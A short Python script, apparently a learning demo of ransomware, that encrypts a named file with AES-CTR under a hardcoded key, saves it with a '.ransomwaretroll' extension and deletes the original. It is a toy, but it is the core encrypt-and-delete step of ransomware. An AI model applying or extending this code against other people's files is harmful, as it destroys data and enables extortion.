import os
import pyaes
import sys

if len(sys.argv) < 2:
    print("Uso: python encrypt_file.py <nome_do_arquivo>")
    sys.exit(1)

file_name = sys.argv[1]

try:
    with open(file_name, "rb") as file:
        file_data = file.read()

    key = b"testeransomwares"
    aes = pyaes.AESModeOfOperationCTR(key)

    crypto_data = aes.encrypt(file_data)

    new_file_name = file_name + ".ransomwaretroll"
    with open(new_file_name, "wb") as new_file:
        new_file.write(crypto_data)

    os.remove(file_name)
    print(f"Arquivo '{file_name}' criptografado com sucesso para '{new_file_name}'.")

except FileNotFoundError:
    print(f"Erro: O arquivo '{file_name}' não foi encontrado.")
    sys.exit(1)
except Exception as e:
    print(f"Ocorreu um erro: {e}")
    sys.exit(1)

